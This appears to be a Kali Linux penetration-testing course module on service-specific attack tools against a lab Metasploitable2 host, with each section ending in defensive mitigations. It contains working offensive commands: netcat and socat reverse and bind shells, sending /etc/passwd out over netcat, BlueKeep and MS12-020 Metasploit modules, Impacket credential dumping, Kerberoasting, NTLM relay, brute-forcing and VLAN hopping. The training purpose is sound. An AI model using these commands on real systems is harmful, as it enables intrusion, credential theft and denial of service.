# 16 — Services and Other Tools

This module covers essential Kali services, networking utilities, protocol-specific attack tools, and miscellaneous tools that don't fit neatly into earlier categories — but are critical knowledge for a complete security practitioner.

---

## OSI Layer Context

This module spans all layers — it is a reference for tools tied to specific protocols and services.

| Layer | Protocols / Services Covered |
|-------|-------------------------------|
| **L7 Application** | SSH, FTP, SMTP, POP3, IMAP, DNS, HTTP, LDAP, RDP, VNC, NFS, Telnet |
| **L6 Presentation** | TLS/SSL testing, OpenSSL toolkit |
| **L5 Session** | RPC endpoint enumeration, NetBIOS sessions |
| **L4 Transport** | Netcat, Socat — raw TCP/UDP manipulation |
| **L3 Network** | Routing protocols (OSPF, BGP — via GNS3), traceroute, scapy |
| **L2 Data Link** | 802.1Q VLAN hopping, CDP/LLDP attacks |
| **L1 Physical** | Serial consoles, physical network tap |

---

## Logical Order

```
1. Understand the service (what protocol, what port, what it exposes)
2. Test default/anonymous access
3. Brute-force credentials if needed (Hydra — module 06)
4. Enumerate service-specific information
5. Test for known CVEs (NSE scripts, searchsploit)
6. Test protocol-specific attack (e.g. DNS zone transfer, FTP bounce, SMTP open relay)
7. Document findings
```

---

## Tools by Service / Protocol

### Netcat (nc) — The Swiss Army Knife

```bash
# TCP banner grab
nc -nv 192.168.56.102 22      # SSH banner
nc -nv 192.168.56.102 80      # HTTP banner
nc -nv 192.168.56.102 25      # SMTP banner

# Send HTTP request manually
echo -e "GET / HTTP/1.0\r\nHost: 192.168.56.102\r\n\r\n" | nc 192.168.56.102 80

# Listen for connection (simple TCP server)
nc -lvnp 4444

# Transfer a file
# Receiver:
nc -lvnp 5555 > received_file.txt
# Sender:
nc 192.168.56.1 5555 < /etc/passwd

# Reverse shell listener
nc -lvnp 4444
# Target executes: nc -e /bin/bash 192.168.56.1 4444

# Bind shell (target listens)
nc -lvnp 4444 -e /bin/bash
# Attacker connects: nc 192.168.56.102 4444

# Port scanner (basic)
nc -zv 192.168.56.102 20-100 2>&1 | grep succeeded

# UDP mode
nc -u 192.168.56.102 161    # SNMP
```

**OSI Layer:** L4 (TCP/UDP), L7 (banner)  
**Weakness exposed:** Cleartext services, unfiltered ports, anonymous access  
**Defense:** Remove unnecessary services; firewall everything; use encrypted alternatives

---

### Socat — Advanced Socket Tool

```bash
# TCP banner grab
socat - TCP:192.168.56.102:22

# Encrypted reverse shell (SSL)
# Listener (Kali):
socat OPENSSL-LISTEN:4444,cert=/tmp/cert.pem,verify=0 -
# Target:
socat OPENSSL:192.168.56.1:4444,verify=0 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane

# Generate cert for above:
openssl req -newkey rsa:2048 -nodes -keyout /tmp/cert.key -x509 \
  -days 365 -out /tmp/cert.crt
cat /tmp/cert.key /tmp/cert.crt > /tmp/cert.pem

# Port relay (forward port to another host)
socat TCP-LISTEN:8080,fork TCP:192.168.1.5:80

# UDP to TCP relay
socat TCP-LISTEN:5000,fork UDP:192.168.56.102:514
```

**OSI Layer:** L4, L6 (SSL)  
**Weakness exposed:** Encrypted reverse shells bypass cleartext IDS inspection  
**Defense:** SSL inspection on egress; behavioral detection; EDR

---

### OpenSSL — TLS/SSL Testing

```bash
# Connect and inspect certificate
openssl s_client -connect 192.168.56.102:443

# Check supported protocols
openssl s_client -connect 192.168.56.102:443 -ssl3   # SSLv3
openssl s_client -connect 192.168.56.102:443 -tls1   # TLS 1.0
openssl s_client -connect 192.168.56.102:443 -tls1_1 # TLS 1.1
openssl s_client -connect 192.168.56.102:443 -tls1_2 # TLS 1.2

# List supported cipher suites
nmap --script ssl-enum-ciphers -p 443 192.168.56.102

# Check certificate expiry
echo | openssl s_client -connect 192.168.56.102:443 2>/dev/null \
  | openssl x509 -noout -dates

# Check for weak keys
openssl x509 -in /tmp/cert.crt -noout -text | grep "Public-Key"

# STARTTLS for SMTP
openssl s_client -connect 192.168.56.102:25 -starttls smtp

# Generate a self-signed cert
openssl req -newkey rsa:4096 -nodes -keyout server.key \
  -x509 -days 365 -out server.crt
```

**OSI Layer:** L6 (TLS), L7 (application)  
**Weakness exposed:** Expired certs, weak protocols (SSLv3/TLS1.0), small key sizes, self-signed certs  
**Defense:** TLS 1.2+ only; 2048+ bit RSA or 256-bit EC; cert monitoring; automate renewal (Let's Encrypt)

---

### SSH Service Testing

```bash
# Banner and version
nc -nv 192.168.56.102 22

# Key exchange algorithms and ciphers
nmap --script ssh2-enum-algos 192.168.56.102

# Brute-force (module 06)
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102

# User enumeration (OpenSSH < 7.7 — CVE-2018-15473)
# msfconsole:
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS 192.168.56.102
set USER_FILE /usr/share/seclists/Usernames/top-usernames-shortlist.txt
run

# SSH audit
sudo apt install ssh-audit -y
ssh-audit 192.168.56.102
```

**OSI Layer:** L7 (SSH), L4 (TCP 22)  
**Weakness exposed:** Weak passwords, old algorithms (DES-CBC, arcfour), user enumeration  
**Defense:** Key-based auth; disable password auth; modern algorithms only; fail2ban

---

### FTP Service Testing

```bash
# Anonymous login test
ftp 192.168.56.102
# Username: anonymous  Password: (blank or email)
# If accepted: ls, get, put

# Nmap FTP scripts
sudo nmap --script ftp-anon,ftp-bounce,ftp-vsftpd-backdoor,ftp-brute 192.168.56.102

# Metasploit FTP anonymous scanner
msfconsole
use auxiliary/scanner/ftp/anonymous
set RHOSTS 192.168.56.0/24
run

# FTP bounce attack (use FTP server to scan internal network)
# nmap -b ftp-bounce-host target_internal_ip
sudo nmap -b anonymous@192.168.56.102 10.10.10.0/24

# FTP credential brute-force
hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://192.168.56.102
```

**OSI Layer:** L7 (FTP), L4 (TCP 21/20)  
**Weakness exposed:** Anonymous access, plaintext transfer, bounce attacks  
**Defense:** Disable anonymous FTP; use SFTP/FTPS; firewall FTP PORT command

---

### SMTP Service Testing

```bash
# Banner grab
nc -nv 192.168.56.102 25

# Manual SMTP commands
# (check for open relay — will relay email for any domain)
telnet 192.168.56.102 25
EHLO test.com
MAIL FROM:<test@test.com>
RCPT TO:<victim@gmail.com>   # if accepted = open relay!
DATA
Subject: Test
Test body
.
QUIT

# User enumeration via VRFY and EXPN
nc 192.168.56.102 25
VRFY root        # if 250 = user exists
VRFY admin
EXPN admins      # expand mailing list

# Nmap SMTP scripts
sudo nmap --script smtp-commands,smtp-enum-users,smtp-open-relay 192.168.56.102

# smtp-user-enum tool
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
  -t 192.168.56.102
```

**OSI Layer:** L7 (SMTP), L4 (TCP 25/587/465)  
**Weakness exposed:** Open relay (spam origin), user enumeration, plaintext auth  
**Defense:** Restrict relay to authenticated users; disable VRFY/EXPN; require STARTTLS; SPF/DKIM/DMARC

---

### DNS Service Testing

```bash
# Zone transfer (axfr)
dig @192.168.56.102 target.com AXFR
host -t axfr target.com 192.168.56.102
dnsrecon -d target.com -t axfr

# Subdomain brute-force
dnsrecon -d target.com -t brt -D /usr/share/wordlists/dnsmap.txt

# Cache poisoning check (Kaminsky attack defense)
dig @192.168.56.102 test.com   # check if recursion enabled for external queries

# DNS amplification test (open resolver)
dig +short @192.168.56.102 . NS    # if responds to external = open resolver

# DNSSEC validation check
dig +dnssec @192.168.56.102 target.com
```

**OSI Layer:** L7 (DNS), L4 (UDP/TCP 53)  
**Weakness exposed:** Zone transfer leaks, open recursive resolver, missing DNSSEC  
**Defense:** Restrict AXFR by IP; disable external recursion; enable DNSSEC

---

### LDAP / Active Directory Enumeration

```bash
# Anonymous LDAP bind (older AD configs)
ldapsearch -x -H ldap://192.168.56.102 -b "dc=domain,dc=local"

# Enumerate users
ldapsearch -x -H ldap://192.168.56.102 -b "dc=domain,dc=local" \
  "(objectClass=user)" cn samAccountName

# Authenticated enumeration
ldapsearch -x -H ldap://192.168.56.102 -D "user@domain.local" \
  -w password -b "dc=domain,dc=local"

# Enum4linux LDAP enumeration
enum4linux -l 192.168.56.102

# BloodHound — AD attack path mapping
# Requires SharpHound collector on target
# Then import JSON to BloodHound GUI
sudo neo4j start
bloodhound &
# Browser → http://localhost:7474 → import SharpHound ZIP
# Queries: "Find shortest path to Domain Admins"
```

**OSI Layer:** L7 (LDAP/LDAPS), L4 (TCP 389/636)  
**Weakness exposed:** Anonymous bind, user/group enumeration, attack paths to Domain Admin  
**Defense:** Disable anonymous LDAP bind; require signed LDAP; audit AD permissions with BloodHound

---

### RDP Testing

```bash
# Check RDP is running
sudo nmap -sV -p 3389 192.168.56.102

# Brute-force
hydra -l administrator -P /usr/share/wordlists/rockyou.txt rdp://192.168.56.102

# MS12-020 (BlueScreen DoS)
msfconsole
use auxiliary/dos/windows/rdp/ms12_020_maxchannelids
set RHOSTS 192.168.56.102
run

# BlueKeep (CVE-2019-0708) — unauthenticated RCE
use exploit/windows/rdp/cve_2019_0708_bluekeep_rce
set RHOSTS 192.168.56.102
run

# RDP connection (from Kali)
rdesktop 192.168.56.102
# Or:
xfreerdp /u:administrator /p:password /v:192.168.56.102

# NLA (Network Level Authentication) check
nmap --script rdp-enum-encryption 192.168.56.102 -p 3389
```

**OSI Layer:** L7 (RDP), L4 (TCP 3389)  
**Weakness exposed:** Weak passwords, BlueKeep/DejaBlue RCE, no NLA  
**Defense:** Enable NLA; MFA for RDP (Duo, Cisco DUO); RDP via VPN only; patch KB4499175

---

### VNC Testing

```bash
# Scan for VNC
sudo nmap -sV -p 5900-5910 192.168.56.102
sudo nmap --script vnc-info 192.168.56.102

# Brute-force
hydra -P /usr/share/wordlists/rockyou.txt vnc://192.168.56.102

# Metasploit VNC scanner
msfconsole
use auxiliary/scanner/vnc/vnc_login
set RHOSTS 192.168.56.102
run

# Connect (Kali)
vncviewer 192.168.56.102
```

**OSI Layer:** L7 (RFB protocol), L4 (TCP 5900+)  
**Weakness exposed:** No auth, weak password, unencrypted sessions  
**Defense:** VPN before VNC; password + encryption required; use TigerVNC with TLS

---

### Scapy — Packet Crafting

```python
# Interactive packet crafting — run: sudo scapy

from scapy.all import *

# Craft an ICMP ping
pkt = IP(dst="192.168.56.102") / ICMP()
send(pkt)

# TCP SYN packet
pkt = IP(dst="192.168.56.102") / TCP(dport=80, flags="S")
resp = sr1(pkt, timeout=2)
resp.show()

# ARP who-has
pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst="192.168.56.102")
resp = srp1(pkt, iface="eth0", timeout=2)
print(resp.hwsrc)

# Custom ICMP flood
send(IP(dst="192.168.56.102") / ICMP(), count=100, inter=0.01)

# TCP traceroute
result = traceroute("192.168.56.102")

# Sniff and analyze
sniff(iface="eth0", filter="tcp port 80", count=10, prn=lambda x: x.show())
```

**OSI Layer:** L2–L7 (can craft any layer)  
**Weakness exposed:** Raw socket vulnerabilities, protocol weaknesses  
**Defense:** Anomaly detection; baseline traffic analysis

---

### VLAN Hopping (802.1Q Double Tagging)

```bash
# yersinia — VLAN/STP attacks
sudo yersinia -G   # GUI

# Manual 802.1Q double-tag with scapy:
# Requires access port in native VLAN of a trunk link
from scapy.all import *
pkt = Ether() / Dot1Q(vlan=1) / Dot1Q(vlan=10) / IP(dst="10.10.10.5") / ICMP()
sendp(pkt, iface="eth0")

# DTP attack (convince switch to form a trunk)
yersinia -G → 802.1Q → Send DTP
# If switch accepts → all VLANs visible
```

**OSI Layer:** L2 (802.1Q VLAN tags), L3 (inter-VLAN routing bypass)  
**Weakness exposed:** Native VLAN misconfig; DTP auto-negotiate; access to all VLANs from one  
**Defense:** Disable DTP (`switchport nonegotiate`); native VLAN ≠ any user VLAN; use dedicated native VLAN ID

---

### Impacket Suite — Windows Protocol Tools

```bash
# Impacket is a collection of Python scripts for Windows protocols

# secretsdump — dump credentials remotely
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py \
  administrator:password@192.168.56.102

# psexec — remote execution via SMB
python3 /usr/share/doc/python3-impacket/examples/psexec.py \
  administrator:password@192.168.56.102

# wmiexec — WMI-based remote execution
python3 /usr/share/doc/python3-impacket/examples/wmiexec.py \
  administrator:password@192.168.56.102 "ipconfig /all"

# smbclient-like access
python3 /usr/share/doc/python3-impacket/examples/smbclient.py \
  administrator:password@192.168.56.102

# GetNPUsers — AS-REP roasting (Kerberos accounts without preauthentication)
python3 /usr/share/doc/python3-impacket/examples/GetNPUsers.py \
  domain.local/ -no-pass -usersfile /tmp/users.txt -dc-ip 192.168.56.102
# → captures AS-REP hashes → crack with hashcat -m 18200

# GetUserSPNs — Kerberoasting (request TGS for service accounts)
python3 /usr/share/doc/python3-impacket/examples/GetUserSPNs.py \
  domain.local/user:password -dc-ip 192.168.56.102 -request
# → captures TGS hashes → crack with hashcat -m 13100

# ntlmrelayx — NTLM relay attack
python3 /usr/share/doc/python3-impacket/examples/ntlmrelayx.py \
  -tf /tmp/targets.txt -smb2support
```

**OSI Layer:** L7 (SMB, WMI, Kerberos, LDAP), L4  
**Weakness exposed:** PtH, Kerberoasting, AS-REP roasting, relay attacks  
**Defense:** SMB signing; Kerberos preauthentication required; strong service account passwords; AES encryption for Kerberos

---

## Essential Kali Services Management

```bash
# Start / stop common services used in labs

# Apache web server (for hosting payloads)
sudo systemctl start apache2
sudo systemctl stop apache2
# Files go to: /var/www/html/

# Simple HTTP server (Python)
python3 -m http.server 8000 --directory /tmp

# SSH service
sudo systemctl start ssh
sudo systemctl stop ssh

# PostgreSQL (for Metasploit DB)
sudo systemctl start postgresql
sudo msfdb start

# OpenVAS (from module 03)
sudo gvm-start
sudo gvm-stop

# Tor
sudo systemctl start tor
sudo systemctl stop tor

# Nginx
sudo systemctl start nginx

# Neo4j (for BloodHound)
sudo neo4j start
sudo neo4j stop

# Check all running services
sudo systemctl list-units --type=service --state=running
```

---

## Hands-On Lab Scenario

**Full protocol sweep of Metasploitable2 at 192.168.56.102**

```bash
# Step 1 — Service discovery
sudo nmap -sV -sC -p- -T4 192.168.56.102 -oA /tmp/full_sweep

# Step 2 — FTP anonymous
ftp 192.168.56.102
# user: anonymous, pass: (blank) → list files

# Step 3 — SMTP user enumeration
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
  -t 192.168.56.102

# Step 4 — DNS zone transfer
dig @192.168.56.102 metasploitable.localdomain AXFR

# Step 5 — LDAP anonymous bind
ldapsearch -x -H ldap://192.168.56.102 -b "" -s base namingContexts

# Step 6 — TLS certificate analysis
openssl s_client -connect 192.168.56.102:443 2>/dev/null | openssl x509 -noout -text

# Step 7 — Netcat banner grab remaining services
for port in 21 22 23 25 80 139 445 3306 5432 6667 8180; do
  echo "=== Port $port ===" 
  echo "" | nc -w2 -nv 192.168.56.102 $port 2>&1 | head -5
done

# Step 8 — Document every finding
```

---

## Security Weaknesses Summary

| Service | Weakness | Impact | Mitigation |
|---------|----------|--------|-----------|
| FTP | Anonymous access, plaintext | File disclosure, credential theft | Disable anon; use SFTP |
| SMTP | Open relay, VRFY/EXPN | Spam, user enumeration | Restrict relay; disable VRFY/EXPN; require auth |
| Telnet | Fully plaintext | Full session capture | Replace with SSH everywhere |
| VNC | No auth or weak password | Full desktop takeover | Strong password; VPN before VNC |
| RDP | Exposed to internet, BlueKeep | RCE, brute-force | NLA; VPN; patch; MFA |
| DNS | Zone transfer, open resolver | Full DNS record leak; amplification DDoS | Restrict AXFR; disable external recursion |
| LDAP | Anonymous bind | AD object enumeration | Disable anonymous bind; require signing |
| SSH | Weak passwords, old algorithms | Brute-force, cipher attacks | Key auth; disable password auth; modern ciphers only |
| 802.1Q VLAN | DTP auto-negotiate, double-tag | VLAN hopping to any segment | Disable DTP; dedicated native VLAN; port security |
| Kerberos | No preauth (AS-REP), weak SPN passwords | Offline hash cracking | Enable preauth on all accounts; strong service passwords |
